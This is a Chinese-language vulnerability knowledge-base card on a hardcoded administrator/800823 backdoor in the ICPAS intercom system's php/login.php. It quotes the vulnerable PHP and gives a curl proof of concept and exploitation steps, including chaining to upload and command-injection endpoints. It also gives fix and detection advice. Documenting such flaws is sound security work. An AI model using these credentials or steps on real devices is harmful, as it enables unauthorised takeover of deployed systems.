---
id: web-generic-auth-icpas-login-php-hardcoded-admin-800823
title: ICPAS php/login.php 硬编码后门账号 administrator/800823：密码等于字面量直接返回管理员会话与全部权限
type: scenario
domain: web
path: web/generic/auth
technique: icpas-login-hardcoded-admin-credential
tags:
- php
- icpas
- auth-bypass
- hardcoded-credential
- backdoor
- device
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V865
  verified_at: '2026-11-16T16:58:59+08:00'
  notes: 已对照原文 login.php 代码逐行核对：'800823'==$pass && 'administrator'==$user 硬编码分支、返回 modules 全1/rights=*/serverrights=*/isadmin=1/token=SESSION、else 分支 UdpSendAndRecvJson 均一致；800823 与既有许可证卡的后门账号描述互补但机制不同（静态口令分支 vs AES 注册码伪造），非同链；原文无成功登录截图，confidence medium 合理；未设置版本，原文无版本标记
url: /docs/web/generic/auth/web-generic-auth-icpas-login-php-hardcoded-admin-800823/
draft: false
kb_aliases:
- ICPAS 硬编码后门账号
- administrator 800823 登录绕过
- login.php 静态口令比较
- IP 网络对讲广播系统后门登录
---

## 一句话结论

ICPAS 的 `php/login.php` 在转发正常登录逻辑之前，先做了一次硬编码口令比较：只要 `jsondata[username]` 等于 `administrator` 且 `jsondata[password]` 等于 `800823`，就直接返回带 `rights: *`、`isadmin: 1`、全部功能模块的管理员会话数据，完全不查数据库、不校验许可证，任何人都能用这组写死在源码里的凭据登录管理后台。

## 原理

- 关键代码：

```php
$postData = $_POST['jsondata'];
if (isset($postData['username'])) {
    $user = $postData['username'];
    $pass = $postData['password'];
    if ('800823' == $pass && 'administrator' == $user) {
        $arr['username'] = 'administrator';
        $arr['password'] = '800823';
        $arr['display'] = 'administrator';
        $arr['modules'] = '1|1|...|1';   // 全部模块置 1
        $arr['rights'] = '*';
        $arr['serverrights'] = '*';
        $arr['isadmin'] = '1';
        $arr['res'] = 1;
        $arr['token'] = 'SESSION';
        echo JSON($arr);
    } else {
        $result = UdpSendAndRecvJson($postData, "login");
        echo $result;
    }
}
```

- 正常的设备登录应转发给后端 AppServer 做账号校验（`UdpSendAndRecvJson($postData, "login")`；同系列卡确认其 PHP→UDP→8888 端口 AppWebService，见 [[web-generic-auth-icpas-license-aes-hardcoded-key-800823]]）；但上面的分支在转发之前就把 `administrator/800823` 截获，绕过了整个后端认证。
- 判断条件是 PHP 宽松比较下的字符串字面量相等，密码 `800823` 与用户名 `administrator` 直接写死在源码里，属于典型后门账号；响应里还回显了这组凭据本身，并给出 `rights: *` / `serverrights: *` / `isadmin: 1`。
- 为什么成立：认证逻辑被实现为“源码里的 if 分支”而不是配置或数据库记录，任何拿到 PHP 源码（可通过同设备 `getjson.php` 任意读或固件解包）的人都能发现；且该分支与许可证状态、机器码无关，无需注册即可登录。
- 原文只给出代码，未给出登录成功截图；代码逻辑明确，但实际响应格式与前端会话绑定方式需在目标上确认，故 confidence 标 medium。原文未标注版本信息。

## 触发条件

- 目标为 ICPAS/IP 网络对讲广播系统，`php/login.php` 可达。
- 设备未删除/修改该硬编码分支（默认固件中存在）。
- 请求以 POST 提交 `jsondata[username]`、`jsondata[password]`（PHP 数组参数格式）。

## 利用步骤

1. 访问登录页或直接向 `php/login.php` 发请求，确认参数格式为 `jsondata[username]`/`jsondata[password]`。
2. 提交 `administrator` / `800823`，观察响应是否直接返回 `res:1`、`isadmin:1`、`rights:*`。
3. 按前端会话格式保存返回的会话数据（如 `token` 字段），携带访问 `main` 等管理页面/接口，确认获得全部权限。
4. 登录后结合同设备上传、任意写、命令注入接口进一步控制设备（如 `upload/my_parser.php`、`php/uploadjson.php`、`php/ping.php`）。

## PoC

```bash
curl -s -X POST 'http://target/php/login.php' \
  --data-urlencode 'jsondata[username]=administrator' \
  --data-urlencode 'jsondata[password]=800823'
# 预期响应包含 "res":1、"isadmin":"1"、"rights":"*"、"serverrights":"*"
```

## 变体与关联

- **同凭据的许可证链**：许可证伪造卡 [[web-generic-auth-icpas-license-aes-hardcoded-key-800823]] 也提到 `administrator/800823` 后门账号，本卡给出其登录实现（`login.php` 静态比较），两卡互补：无许可证也可直接登录。
- **默认口令**：同设备还存在默认 `admin/admin`（见许可证卡原描述），与本卡后门账号一起属于设备默认口令面。
- **源码获取**：可通过同设备 [[web-generic-file-inclusion-icpas-getjson-path-traversal-read]] 读取 `php/login.php` 源码确认凭据；固件解包同样可发现。
- **变体**：同类设备常把测试/维护账号以字面量写进登录处理器或配置 ini，审计时 grep `== $pass`、`administrator`、`password'` 等模式可批量发现。

## 检测与防御

- **修复**：删除硬编码账号分支，认证统一走后端账号库；对内置维护账号强制首次改密或禁用。
- **加固**：升级固件；限制管理接口来源 IP；对 `login.php` 增加速率限制与失败审计；定期用默认口令清单自查。
- **检测**：请求日志中出现 `username=administrator` 且来源异常；登录接口在无许可证状态下返回 `isadmin:1`；源码/固件字符串扫描 `800823`。
